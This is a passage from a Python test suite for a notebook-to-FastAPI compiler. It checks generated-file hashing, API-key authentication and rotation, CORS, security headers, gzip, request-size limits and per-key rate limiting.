    assert _generated_files_sha256(str(output_dir)) != baseline


def test_generated_files_sha256_changes_when_env_example_is_hand_edited(tmp_path):

    from backend.compiler import _generated_files_sha256

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    baseline = _generated_files_sha256(str(output_dir))

    (output_dir / ".env.example").write_text(
        "PORT=9999\n", encoding="utf-8"
    )

    assert _generated_files_sha256(str(output_dir)) != baseline


def test_generated_files_sha256_changes_when_kubernetes_manifest_is_hand_edited(
    tmp_path
):
    """kubernetes.yaml (generate_kubernetes_manifest) is now a real
    compile-produced artifact, like docker-compose.yml/.env.example/
    README.md -- it must participate in the same hand-edit detection
    _generated_files_sha256 already gives those, or GET /api/notebooks'
    own "generated_files_modified_since_compile" would silently miss a
    hand-edit to it.
    """

    from backend.compiler import _generated_files_sha256

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    baseline = _generated_files_sha256(str(output_dir))

    (output_dir / "kubernetes.yaml").write_text(
        "kind: Deployment\n", encoding="utf-8"
    )

    assert _generated_files_sha256(str(output_dir)) != baseline


def test_generated_files_sha256_changes_when_readme_is_hand_edited(tmp_path):
    """README.md is a real compile-produced artifact (generate_readme,
    backend/generator/docker_generator.py) just like Dockerfile/
    docker-compose.yml/.env.example -- a hand-edit to it must be detected
    the identical way theirs already are.
    """

    from backend.compiler import _generated_files_sha256

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    baseline = _generated_files_sha256(str(output_dir))

    (output_dir / "README.md").write_text(
        "hand-edited\n", encoding="utf-8"
    )

    assert _generated_files_sha256(str(output_dir)) != baseline


def test_generated_files_sha256_ignores_files_outside_the_known_set(tmp_path):
    """A generic directory walk would pick up an unrelated file an
    operator (or a later POST /api/export-openapi/export-sdk) dropped
    into output_dir -- this hash must only ever reflect the specific
    files a compile itself actually produces.
    """

    from backend.compiler import _generated_files_sha256

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    baseline = _generated_files_sha256(str(output_dir))

    (output_dir / "openapi.json").write_text("{}", encoding="utf-8")

    assert _generated_files_sha256(str(output_dir)) == baseline


def test_generated_files_sha256_skips_a_missing_file_without_raising(tmp_path):

    from backend.compiler import _generated_files_sha256

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    baseline = _generated_files_sha256(str(output_dir))

    (output_dir / ".dockerignore").unlink()

    changed = _generated_files_sha256(str(output_dir))

    assert changed != baseline  # a missing file still changes the hash
    # ...but doesn't raise, confirmed simply by reaching this assertion.


def test_compiler_pipeline_optional_none_default_param_is_actually_optional(
    tmp_path
):
    """`def greet(name, title=None)` is an extremely common Python idiom
    for an optional parameter. Confirmed live before this fix: the
    generated endpoint 422'd on a request that omitted `title`, because
    the generated Pydantic field was marked required -- default=None was
    indistinguishable from "no default" once extracted.
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "def greet(name: str, title: str = None) -> str:\n"
                            "    return ((title or '') + ' ' + name).strip()\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import sys
sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
resp = client.post(
    "/greet",
    json={{"name": "Ada"}},
    headers={{"X-API-Key": "notebook-to-api-dev-key"}},
)
assert resp.status_code == 200, resp.text
assert resp.json() == {{"result": "Ada"}}, resp.json()
print("OPTIONAL_NONE_DEFAULT_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "OPTIONAL_NONE_DEFAULT_E2E_OK" in proc.stdout


def test_compiler_pipeline_api_key_auth_still_works_end_to_end(tmp_path):
    """Behavioral check that switching the API key comparison to
    hmac.compare_digest didn't change any of the three real outcomes:
    missing header and wrong key both 401, correct key succeeds.
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "def add(a: int, b: int) -> int:\n"
                            "    return a + b\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import sys
sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
payload = {{"a": 1, "b": 2}}

no_header = client.post("/add", json=payload)
assert no_header.status_code == 401, no_header.text

wrong_key = client.post("/add", json=payload, headers={{"X-API-Key": "wrong"}})
assert wrong_key.status_code == 401, wrong_key.text

correct_key = client.post(
    "/add", json=payload, headers={{"X-API-Key": "notebook-to-api-dev-key"}}
)
assert correct_key.status_code == 200, correct_key.text
assert correct_key.json() == {{"result": 3}}, correct_key.json()

print("API_KEY_AUTH_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "API_KEY_AUTH_E2E_OK" in proc.stdout


def test_compiler_pipeline_generated_app_allows_cross_origin_requests_by_default(
    tmp_path,
):
    """Before this, the generated app had no CORS configuration at all --
    a browser-based frontend calling a deployed generated API (the whole
    point of generating one) was blocked by CORS with no way to fix it
    short of hand-editing the generated file.
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "def add(a: int, b: int) -> int:\n"
                            "    return a + b\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import sys
sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)

preflight = client.options(
    "/add",
    headers={{
        "Origin": "https://example.com",
        "Access-Control-Request-Method": "POST",
    }},
)
assert preflight.status_code == 200, preflight.text
# CORSMiddleware emits a literal "*" (not a reflected Origin) when "*" is
# in allow_origins and allow_credentials is False.
assert preflight.headers["access-control-allow-origin"] == "*"

resp = client.post(
    "/add",
    json={{"a": 1, "b": 2}},
    headers={{
        "X-API-Key": "notebook-to-api-dev-key",
        "Origin": "https://example.com",
    }},
)
assert resp.status_code == 200, resp.text
assert resp.headers["access-control-allow-origin"] == "*"
assert "access-control-allow-credentials" not in resp.headers

print("CORS_DEFAULT_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "CORS_DEFAULT_E2E_OK" in proc.stdout


def test_compiler_pipeline_generated_app_respects_configured_allowed_origins(
    tmp_path,
):
    """NOTEBOOK_API_ALLOWED_ORIGINS lets a real deployment lock the
    permissive "*" default down to a known frontend origin, matching the
    dashboard API's own NOTEBOOK_API_ALLOWED_ORIGINS convention (see
    allowed_origins() in backend/dashboard.py).
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "def add(a: int, b: int) -> int:\n"
                            "    return a + b\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import os
import sys
sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

os.environ["NOTEBOOK_API_ALLOWED_ORIGINS"] = "https://allowed.example.com"

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)

allowed = client.post(
    "/add",
    json={{"a": 1, "b": 2}},
    headers={{
        "X-API-Key": "notebook-to-api-dev-key",
        "Origin": "https://allowed.example.com",
    }},
)
assert allowed.status_code == 200, allowed.text
assert allowed.headers["access-control-allow-origin"] == "https://allowed.example.com"

disallowed = client.post(
    "/add",
    json={{"a": 1, "b": 2}},
    headers={{
        "X-API-Key": "notebook-to-api-dev-key",
        "Origin": "https://not-allowed.example.com",
    }},
)
assert "access-control-allow-origin" not in disallowed.headers

print("CORS_CONFIGURED_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "CORS_CONFIGURED_E2E_OK" in proc.stdout


def test_compiler_pipeline_generated_app_stamps_security_headers_on_every_response(
    tmp_path,
):
    """Confirmed exploitable before this fix: a real compiled app set
    none of X-Content-Type-Options/X-Frame-Options/Referrer-Policy on any
    response -- not the ones a client actually wants (2xx), and not the
    ones where a browser's own default MIME-sniffing/framing behavior
    matters just as much: a 401 (invalid key), a 413 (oversized body,
    from MaxRequestBodySizeMiddleware -- registered *before* this new
    middleware, so it must still see a response this middleware wraps),
    and even /docs itself.
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "def add(a: int, b: int) -> int:\n"
                            "    return a + b\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import os
import sys
sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

os.environ["NOTEBOOK_API_MAX_REQUEST_BYTES"] = "50"

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}


def assert_hardened(resp):
    assert resp.headers["X-Content-Type-Options"] == "nosniff", resp.headers
    assert resp.headers["X-Frame-Options"] == "DENY", resp.headers
    assert resp.headers["Referrer-Policy"] == "no-referrer", resp.headers


success = client.post("/add", json={{"a": 1, "b": 2}}, headers=headers)
assert success.status_code == 200, success.text
assert_hardened(success)

unauthorized = client.post("/add", json={{"a": 1, "b": 2}}, headers={{"X-API-Key": "wrong"}})
assert unauthorized.status_code == 401, unauthorized.text
assert_hardened(unauthorized)

oversized = client.post(
    "/add", json={{"a": 1, "b": 2, "padding": "x" * 200}}, headers=headers,
)
assert oversized.status_code == 413, oversized.text
assert_hardened(oversized)

docs = client.get("/docs")
assert docs.status_code == 200, docs.text
assert_hardened(docs)

print("SECURITY_HEADERS_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "SECURITY_HEADERS_E2E_OK" in proc.stdout


def test_compiler_pipeline_generated_app_stamps_x_process_time_ms(tmp_path):
    """Confirmed exploitable before this fix: a real compiled app gave an
    operator no way to see per-request latency at all -- no header, no
    endpoint -- short of instrumenting it externally.
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "def add(a: int, b: int) -> int:\n"
                            "    return a + b\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import sys
sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
resp = client.get("/health")
assert resp.status_code == 200, resp.text
elapsed_ms = float(resp.headers["X-Process-Time-Ms"])
assert elapsed_ms >= 0, resp.headers

auto_id_resp = client.get("/health")
assert auto_id_resp.headers["X-Request-ID"], auto_id_resp.headers

echoed_resp = client.get("/health", headers={{"X-Request-ID": "caller-supplied-xyz"}})
assert echoed_resp.headers["X-Request-ID"] == "caller-supplied-xyz", echoed_resp.headers

print("PROCESS_TIME_HEADER_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "PROCESS_TIME_HEADER_E2E_OK" in proc.stdout


def test_compiler_pipeline_generated_app_gzip_compresses_a_large_response(tmp_path):
    """Confirmed exploitable before this fix: a real compiled app never
    compressed any response, no matter how large -- a caller sending
    Accept-Encoding: gzip against an endpoint returning a large payload
    still always got the full uncompressed body back, a real bandwidth
    cost this app had no way to avoid on its own. Only kicks in when the
    caller's own Accept-Encoding actually asks for it (Accept-Encoding:
    identity must still get an uncompressed response), and the
    decompressed content must still be exactly right either way.
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "def get_large_payload() -> str:\n"
                            "    return 'x' * 2000\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import os
import sys
sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

compressed = client.post(
    "/get_large_payload", json={{}}, headers={{**headers, "Accept-Encoding": "gzip"}},
)
assert compressed.status_code == 200, compressed.text
assert compressed.headers.get("content-encoding") == "gzip", compressed.headers
assert compressed.json() == {{"result": "x" * 2000}}, compressed.json()

uncompressed = client.post(
    "/get_large_payload", json={{}}, headers={{**headers, "Accept-Encoding": "identity"}},
)
assert uncompressed.status_code == 200, uncompressed.text
assert "content-encoding" not in uncompressed.headers, uncompressed.headers
assert uncompressed.json() == {{"result": "x" * 2000}}, uncompressed.json()

print("GZIP_COMPRESSION_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "GZIP_COMPRESSION_E2E_OK" in proc.stdout


def test_compiler_pipeline_generated_app_rejects_an_oversized_request_body(tmp_path):
    """Before this, every endpoint on the generated app accepted a JSON
    request body of any size -- unlike this tool's own dashboard
    /api/upload, which has always capped uploads at MAX_UPLOAD_BYTES (see
    routes/upload.py) for exactly this reason. Configurable via
    NOTEBOOK_API_MAX_REQUEST_BYTES, matching the NOTEBOOK_API_* env-var
    convention this generated app's other limits already follow.
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "def add(a: int, b: int) -> int:\n"
                            "    return a + b\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import os
import sys
sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

os.environ["NOTEBOOK_API_MAX_REQUEST_BYTES"] = "50"

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

small = client.post("/add", json={{"a": 1, "b": 2}}, headers=headers)
assert small.status_code == 200, small.text
assert small.json() == {{"result": 3}}, small.json()

oversized = client.post(
    "/add",
    json={{"a": 1, "b": 2, "padding": "x" * 200}},
    headers=headers,
)
assert oversized.status_code == 413, oversized.text
assert "50 bytes" in oversized.text, oversized.text

print("MAX_REQUEST_BODY_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "MAX_REQUEST_BODY_E2E_OK" in proc.stdout


def test_compiler_pipeline_generated_app_rejects_an_oversized_chunked_request_body(
    tmp_path,
):
    """The limit only looked at a declared Content-Length, so a chunked
    request (Transfer-Encoding: chunked, no Content-Length) of any size
    was read in full and answered 200 -- the unbounded-memory hole the
    limit exists to close. The bytes actually received are now counted.
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "def add(a: int, b: int) -> int:\n"
                            "    return a + b\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import os
import sys
sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

os.environ["NOTEBOOK_API_MAX_REQUEST_BYTES"] = "50"

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{
    "X-API-Key": "notebook-to-api-dev-key",
    "Content-Type": "application/json",
}}


def chunks(padding):
    yield b'{{"a": 1, "b": 2, "padding": "'
    yield b"x" * padding
    yield b'"}}'


small = client.post("/add", content=chunks(0), headers=headers)
assert small.status_code == 200, small.text
assert small.json() == {{"result": 3}}, small.json()

oversized = client.post("/add", content=chunks(200), headers=headers)
assert oversized.status_code == 413, (oversized.status_code, oversized.text)
assert "50 bytes" in oversized.text, oversized.text

print("CHUNKED_BODY_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "CHUNKED_BODY_E2E_OK" in proc.stdout


def test_compiler_pipeline_generated_app_default_request_body_limit_allows_normal_requests(
    tmp_path,
):
    """The default (10MB, matching MAX_UPLOAD_BYTES's own default) must
    not reject an ordinary, unconfigured request -- this middleware is
    meant to catch genuinely oversized bodies, not interfere with normal
    usage when NOTEBOOK_API_MAX_REQUEST_BYTES is left unset.
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "def add(a: int, b: int) -> int:\n"
                            "    return a + b\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import sys
sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
resp = client.post(
    "/add",
    json={{"a": 1, "b": 2}},
    headers={{"X-API-Key": "notebook-to-api-dev-key"}},
)
assert resp.status_code == 200, resp.text
assert resp.json() == {{"result": 3}}, resp.json()

print("MAX_REQUEST_BODY_DEFAULT_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "MAX_REQUEST_BODY_DEFAULT_E2E_OK" in proc.stdout


def test_compiler_pipeline_supports_zero_downtime_api_key_rotation(tmp_path):
    """Confirmed exploitable before this fix: /auth/info advertised
    'key_rotation': True, but the generated app only ever read a single
    key from NOTEBOOK_API_KEY -- there was no way to accept an old and a
    new key at once, so "rotating" the key meant a hard cutover where
    every client using the old key started getting 401s the moment the
    env var changed. NOTEBOOK_API_KEY is now a comma-separated list, so
    both an old and a new key can be valid at once during a rotation
    window.
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "def add(a: int, b: int) -> int:\n"
                            "    return a + b\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import os
import sys

os.environ["NOTEBOOK_API_KEY"] = "old-key, new-key"

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
payload = {{"a": 1, "b": 2}}

old_key = client.post("/add", json=payload, headers={{"X-API-Key": "old-key"}})
assert old_key.status_code == 200, old_key.text

new_key = client.post("/add", json=payload, headers={{"X-API-Key": "new-key"}})
assert new_key.status_code == 200, new_key.text

unrelated_key = client.post("/add", json=payload, headers={{"X-API-Key": "someone-elses-key"}})
assert unrelated_key.status_code == 401, unrelated_key.text

info = client.get("/auth/info")
assert info.json()["configured_keys"] == 2, info.json()

print("API_KEY_ROTATION_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "API_KEY_ROTATION_E2E_OK" in proc.stdout


def test_compiler_pipeline_rate_limiting_disabled_by_default(tmp_path):
    """NOTEBOOK_API_RATE_LIMIT_PER_MINUTE defaults to "0", which must
    mean unlimited (the previous, pre-rate-limiting behavior) rather than
    "zero requests allowed" -- a request volume well past any real
    per-minute limit still succeeds every time, and /auth/info reports
    the feature as off.
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "def add(a: int, b: int) -> int:\n"
                            "    return a + b\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}
payload = {{"a": 1, "b": 2}}

for _ in range(25):
    resp = client.post("/add", json=payload, headers=headers)
    assert resp.status_code == 200, resp.text

info = client.get("/auth/info").json()
assert info["rate_limiting"] is False, info
assert info["rate_limit_per_minute"] is None, info

print("RATE_LIMIT_DISABLED_BY_DEFAULT_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "RATE_LIMIT_DISABLED_BY_DEFAULT_E2E_OK" in proc.stdout


def test_compiler_pipeline_rate_limit_returns_429_once_exceeded(tmp_path):
    """NOTEBOOK_API_RATE_LIMIT_PER_MINUTE, once set, caps how many
    requests a single API key may make per rolling 60s window -- the
    (N+1)th request within the window must be rejected with 429 and a
    Retry-After header, while a *different* key's own window is
    unaffected (tracked independently per key, not globally).
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "def add(a: int, b: int) -> int:\n"
                            "    return a + b\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import os
import sys

os.environ["NOTEBOOK_API_KEY"] = "key-a, key-b"
os.environ["NOTEBOOK_API_RATE_LIMIT_PER_MINUTE"] = "2"

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
payload = {{"a": 1, "b": 2}}
headers_a = {{"X-API-Key": "key-a"}}
headers_b = {{"X-API-Key": "key-b"}}

first = client.post("/add", json=payload, headers=headers_a)
assert first.status_code == 200, first.text

second = client.post("/add", json=payload, headers=headers_a)
assert second.status_code == 200, second.text

third = client.post("/add", json=payload, headers=headers_a)
assert third.status_code == 429, third.text
assert "Retry-After" in third.headers, third.headers
assert int(third.headers["Retry-After"]) >= 1, third.headers

other_key = client.post("/add", json=payload, headers=headers_b)
assert other_key.status_code == 200, other_key.text

info = client.get("/auth/info").json()
assert info["rate_limiting"] is True, info
assert info["rate_limit_per_minute"] == 2, info

print("RATE_LIMIT_429_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "RATE_LIMIT_429_E2E_OK" in proc.stdout


def test_compiler_pipeline_rate_limit_sends_x_ratelimit_headers(tmp_path):
    """Confirmed exploitable before this fix: a rate-limited request only
    ever got a Retry-After header, and only once it had already been
    rejected with 429 -- there was no X-RateLimit-Limit/-Remaining/-Reset
    on a *successful* response (the standard GitHub/Stripe-style
    contract), so a well-behaved caller had no way to see it was about to
    be throttled and back off on its own; the only signal was a 429 it
    had already triggered. Each header must also appear on the 429
    response itself, with Remaining pinned to 0 there.
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "def add(a: int, b: int) -> int:\n"
                            "    return a + b\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import os
import sys

os.environ["NOTEBOOK_API_KEY"] = "key-a"
os.environ["NOTEBOOK_API_RATE_LIMIT_PER_MINUTE"] = "2"

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
